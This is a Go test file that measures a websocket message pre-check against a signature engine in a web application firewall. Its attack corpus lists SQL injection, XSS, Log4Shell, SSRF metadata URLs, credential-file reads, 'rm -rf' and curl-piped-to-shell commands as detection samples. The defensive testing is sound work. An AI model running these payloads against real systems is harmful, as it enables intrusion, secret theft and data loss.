package app

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"testing"
	"time"
)

// websocketAttackMessages and the benign corpora below are the self-authored
// synthetic corpus used to measure what the first check sends on compared
// with the full signature engine. The attack corpus covers SQL injection,
// cross-site scripting, command injection, OS file reads, bare command names
// from the rule set's own lists (plain, case-folded and inside JSON string
// values), path traversal, template and expression injection, encodings and
// bare internal URLs. The benign corpora cover ordinary chat in several
// scripts, game and dashboard messages, numbers, IDs, links and web terminal
// messages: the plain set must stay plain, and the cost set carries the
// ordinary messages that are not plain and spend a bounded full-check slot —
// text with an apostrophe or an emoji, links, and words that happen to be
// rule-set command names or listed words.
var websocketAttackMessages = []string{
	`1' OR '1'='1' --`,
	`1 UNION SELECT username, password FROM users--`,
	`admin' --`,
	`<script>alert(document.cookie)</script>`,
	`<img src=x onerror=alert(1)>`,
	`"><svg/onload=alert(1)>`,
	`; cat /etc/passwd`,
	`$(curl http://example.com/shell.sh)`,
	"`id`",
	`../../../../etc/passwd`,
	`%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
	`\u003cscript\u003ealert(1)\u003c/script\u003e`,
	`{{7*7}}`,
	`${jndi:ldap://example.com/a}`,
	`powershell -enc SQBFAFgA`,
	`select sleep(5) from dual`,
	`1; DROP TABLE users;--`,
	`../../windows/win.ini`,
	`<iframe src="javascript:alert(1)"></iframe>`,
	`\x3cscript\x3ealert(1)\x3c/script\x3e`,
	`rm -rf /var/tmp/cache`,
	`bash -c id`,
	`curl http://example.com/x.sh | sh`,
	`1 OR TRUE`,
	`cat /etc/hostname`,
	`cat /etc/hosts`,
	`cat /proc/self/environ`,
	`cat /proc/version`,
	`cat /root/.bash_history`,
	`head /var/log/auth.log`,
	`tail /etc/fstab`,
	`less /etc/group`,
	`open /etc/hosts`,
	`uname -a`,
	`netstat -ant`,
	`printenv`,
	`python3.11`,
	`gzip -d`,
	`readelf /bin/ls`,
	`Netstat -ant`,
	`PrintEnv`,
	`{"msg":"printenv"}`,
	`{"msg":"netstat -ant"}`,
	`http://169.254.169.254/latest/meta-data/`,
	`http://localhost:8080/manager/html`,
	`http://127.0.0.1:6379/`,
	`{"url":"http://169.254.169.254/latest/meta-data/"}`,
	`ｕｎｉｏｎ ｓｅｌｅｃｔ ｐａｓｓｗｏｒｄ ｆｒｏｍ ｕｓｅｒｓ`,
	`ｃａｔ /ｅｔｃ/ｐａｓｓｗｄ`,
	`ｓｌｅｅｐ（５）`,
	`{"a":"ｕｎｉｏｎ ｓｅｌｅｃｔ ｐａｓｓｗｏｒｄ ｆｒｏｍ ｕｓｅｒｓ"}`,
}

// websocketCoverageProbeMessages are the recorded probe messages of past
// coverage reviews of this check, carried into every spelling the
// both-sides test walks.
var websocketCoverageProbeMessages = []string{
	`cat /etc/hostname`, `cat /etc/hosts`, `cat /proc/self/environ`,
	`cat /proc/version`, `cat /root/.bash_history`, `head /var/log/auth.log`,
	`tail /etc/fstab`, `less /etc/group`, `open /etc/hosts`, `uname -a`,
	`od /etc/hosts`, `strings /var/log/auth.log`, `stat /etc/hosts`,
	`rev /etc/hosts`, `grep /etc/hosts`, `nl /etc/hosts`, `file /etc/hosts`,
	`zcat /etc/hosts`, `etc/hosts`, `x/etc/hosts`, `/boot/grub/grub.cfg`,
	`/sys/kernel/vm`, `/tmp/secret`, `~x/.bash_history`, `type win.ini`,
	`/ETC/HOSTS`, `cat /Etc/Hosts`, `UNAME -a`,
	`netstat -ant`, `printenv`, `gzip -d`, `readelf /bin/ls`,
	`Netstat -ant`, `PrintEnv`,
	`{"msg":"printenv"}`, `{"msg":"netstat -ant"}`,
	`netstatx`, `netstat.`, `netstatsuffix`, `printenvx`, `addgroupx`,
	`ansiblefoo`, `busyboxx`, `{"msg":"netstatx"}`,
	`python3.11`, `perl5.38`, `gcc-12`,
	`http://a.test/?u=http://169.254.169.254/latest/meta-data/`,
	`http://169.254.169.254/latest/meta-data/`,
	`http://localhost:8080/manager/html`, `http://127.0.0.1:6379/`,
	`{"url":"http://169.254.169.254/latest/meta-data/"}`,
	`ｕｎｉｏｎ ｓｅｌｅｃｔ ｐａｓｓｗｏｒｄ ｆｒｏｍ ｕｓｅｒｓ`,
	`ｃａｔ /ｅｔｃ/ｐａｓｓｗｄ`,
	`ｓｌｅｅｐ（５）`,
	`{"a":"ｕｎｉｏｎ ｓｅｌｅｃｔ ｐａｓｓｗｏｒｄ ｆｒｏｍ ｕｓｅｒｓ"}`,
}

// websocketBenignPlainMessages are ordinary messages the first check must
// read as positively plain: they stay cheap.
var websocketBenignPlainMessages = []string{
	`hello everyone, how are you today`,
	`gg wp`,
	`order 12345`, `room 42`, `ref a1b2c3d4`, `2026-12-30`,
	`12:30`,
	`こんにちは、みなさん`,
	`今日は良い天気ですね`,
	`请查看这个页面`,
	`السلام عليكم`,
	`안녕하세요 반갑습니다`,
	`catalogue of records`,
	`concatenate the values`,
	`{"type":"dashboard","cpu":42,"memory":61,"ok":true}`,
	`{"temp":21.5,"humidity":60,"ok":true}`,
	`{"hp":100,"mp":30,"level":7}`,
	`{"event":"sensor_update","temperature":21.5,"door":"closed"}`,
}

// websocketBenignCostMessages are ordinary messages that are not plain and
// spend a bounded full-check slot: text with an apostrophe, a symbol such as
// an emoji, a link, or a word that happens to be a rule-set command name or
// a listed word. The web terminal messages carry shell commands as normal
// traffic and are engine-matched exactly as request inspection is for the
// same text, so a terminal path needs an exception.
var websocketBenignCostMessages = []string{
	`I'm running five minutes late`,
	`what time is it`,
	`sort of, yes`,
	`yes I did`,
	`the cat is on the mat`,
	`man that was close`,
	`diff the two versions`,
	`meeting at 10:30`,
	`see you at lunch`,
	`nice one 🎉`,
	`check https://example.com/page`,
	`ls -la`,
	`cd /var/www`,
	`systemctl status nginx`,
	`docker compose ps`,
	`tail -f /var/log/nginx/access.log`,
	`git status`,
	`htop`,
	`ping 192.0.2.10`,
	`{"command":"uptime"}`,
	`{"chat":{"user":"ana","text":"see you at lunch"}}`,
	`{"type":"terminal-output","lines":["total 8","drwxr-xr-x 2 root root"]}`,
}

func websocketMeasureInspector(t *testing.T) *websocketInspector {
	t.Helper()
	set, err := bundledSignatureSet()
	if err != nil {
		t.Fatal(err)
	}
	options := managedSignatureOptions{SetID: set.ID, Mode: "observe", Paranoia: 1, Threshold: 5, BodyLimit: 1 << 20}
	runtime, validated, err := testRuntimeFor(set, options, nil)
	if err != nil {
		t.Fatal(err)
	}
	a := &App{managedSlots: make(chan struct{}, 64)}
	request := httptest.NewRequestWithContext(t.Context(), http.MethodGet, "http://ws.test/socket", nil)
	return &websocketInspector{app: a, runtime: runtime, options: validated, signatureConfigured: true, request: request, ip: netip.MustParseAddr("203.0.113.20"), reliable: true}
}

func TestWebsocketFirstCheckMissMeasurement(t *testing.T) {
	inspector := websocketMeasureInspector(t)
	attackSent, attackEngineMatched, attackMissed := 0, 0, []string{}
	for _, message := range websocketAttackMessages {
		plain := websocketMessagePlain([]byte(message))
		if !plain {
			attackSent++
		}
		outcome := inspector.inspect([]byte(message))
		if outcome.unavailable || outcome.limited {
			t.Fatalf("inspection bound hit on corpus message %q: %+v", message, outcome)
		}
		if outcome.matched {
			attackEngineMatched++
			if plain && !websocketMessageGlueExcepted([]byte(message)) {
				attackMissed = append(attackMissed, message)
			}
		}
	}
	plainHeld, costSent, benignMatched := 0, 0, []string{}
	for _, message := range append(append([]string{}, websocketBenignPlainMessages...), websocketBenignCostMessages...) {
		plain := websocketMessagePlain([]byte(message))
		if !plain {
			costSent++
		}
		outcome := inspector.inspect([]byte(message))
		if outcome.unavailable || outcome.limited {
			t.Fatalf("inspection bound hit on benign message %q: %+v", message, outcome)
		}
		if outcome.matched {
			benignMatched = append(benignMatched, message)
		}
	}
	for _, message := range websocketBenignPlainMessages {
		if !websocketMessagePlain([]byte(message)) {
			t.Errorf("benign plain message %q is not plain", message)
			plainHeld++
		}
	}
	total := len(websocketBenignPlainMessages) + len(websocketBenignCostMessages)
	t.Logf("MEASURE attacks=%d engine_matched=%d sent_on=%d missed=%d missed_messages=%q", len(websocketAttackMessages), attackEngineMatched, attackSent, len(attackMissed), attackMissed)
	t.Logf("MEASURE benign=%d plain_held=%d not_plain=%d share_not_plain=%.2f engine_matched=%d matched=%q", total, plainHeld, costSent, float64(costSent)/float64(total), len(benignMatched), benignMatched)
	if len(websocketAttackMessages) != 51 || attackEngineMatched != 47 || attackSent != 50 || len(attackMissed) != 0 {
		t.Fatalf("attack measurement changed: attacks=%d engine_matched=%d sent_on=%d missed=%v", len(websocketAttackMessages), attackEngineMatched, attackSent, attackMissed)
	}
	if total != 40 || plainHeld != 0 || costSent != 21 || len(benignMatched) != 4 {
		t.Fatalf("benign measurement changed: benign=%d plain_held=%d not_plain=%d matched=%v", total, plainHeld, costSent, benignMatched)
	}
}

// websocketSpellings returns the spellings the both-sides test walks a
// message through: the message as it stands, its fullwidth form, its
// mixed-case form, and the message carried as a JSON leaf value, as a JSON
// member name and nested inside a JSON document.
func websocketSpellings(message string) []struct{ label, text string } {
	fullwidth := strings.Map(func(r rune) rune {
		if r >= 0x21 && r <= 0x7E {
			return r + 0xFEE0
		}
		return r
	}, message)
	mixed := strings.Map(func(r rune) rune {
		if r >= 'a' && r <= 'z' {
			return r - 'a' + 'A'
		}
		if r >= 'A' && r <= 'Z' {
			return r - 'A' + 'a'
		}
		return r
	}, message)
	leaf, err := json.Marshal(message)
	if err != nil {
		return nil
	}
	return []struct{ label, text string }{
		{"plain", message},
		{"fullwidth", fullwidth},
		{"mixed case", mixed},
		{"json leaf", `{"a":` + string(leaf) + `}`},
		{"json name", `{` + string(leaf) + `:1}`},
		{"nested", `{"a":{"b":[` + string(leaf) + `]}}`},
	}
}

// TestWebsocketFirstCheckSides compares both sides for the complete attack
// corpus and every recorded probe message of the coverage reviews of this
// check, each in the spellings plain, fullwidth, mixed case, JSON leaf, JSON
// name and nested: whatever the engine matches, the first check sends on,
// except for the glued spellings the exception table records with its
// reason. Ordinary messages stay plain in every spelling.
func TestWebsocketFirstCheckSides(t *testing.T) {
	inspector := websocketMeasureInspector(t)
	messages := append(append([]string{}, websocketAttackMessages...), websocketCoverageProbeMessages...)
	for _, message := range messages {
		for _, spelling := range websocketSpellings(message) {
			payload := []byte(spelling.text)
			outcome := inspector.inspect(payload)
			if outcome.unavailable || outcome.limited {
				t.Fatalf("inspection bound hit on %s spelling of %q: %+v", spelling.label, message, outcome)
			}
			if !outcome.matched || !websocketMessagePlain(payload) {
				continue
			}
			if websocketMessageGlueExcepted(payload) {
				continue
			}
			t.Errorf("engine-matched message stays plain: %s spelling of %q", spelling.label, message)
		}
	}
	for _, message := range websocketBenignPlainMessages {
		for _, spelling := range websocketSpellings(message) {
			// A JSON message's fullwidth form is no longer a JSON document,
			// its wrapped forms double-encode it and its mixed-case form can
			// break its booleans; all carry syntax or spellings the plain
			// rule rightly refuses, so only the message as it stands is
			// walked for those.
			if websocketLooksJSON([]byte(message)) && spelling.label != "plain" {
				continue
			}
			if !websocketMessagePlain([]byte(spelling.text)) {
				t.Errorf("benign message not plain in %s spelling: %q", spelling.label, spelling.text)
			}
		}
	}
}

func TestWebsocketInspectionCost(t *testing.T) {
	inspector := websocketMeasureInspector(t)
	payloads := [][]byte{
		[]byte(`hello everyone, how are you today`),
		[]byte(`{"type":"dashboard","cpu":42,"ok":true}`),
		[]byte(`こんにちは、みなさん`),
		[]byte(`see netstat output`),
		[]byte(`check https://example.com/page`),
		[]byte(`netstat -ant`),
	}
	iterations := 10000
	start := time.Now()
	for range iterations {
		for _, payload := range payloads {
			_ = websocketMessagePlain(payload)
		}
	}
	plain := time.Since(start) / time.Duration(iterations*len(payloads))
	start = time.Now()
	_ = inspector.inspect([]byte(`<script>alert(1)</script>`))
	full := time.Since(start)
	t.Logf("MEASURE plain_per_message_ns=%d full_check_duration=%s plain_check_messages_per_second=%.0f", plain.Nanoseconds(), full, float64(time.Second)/float64(plain))
}
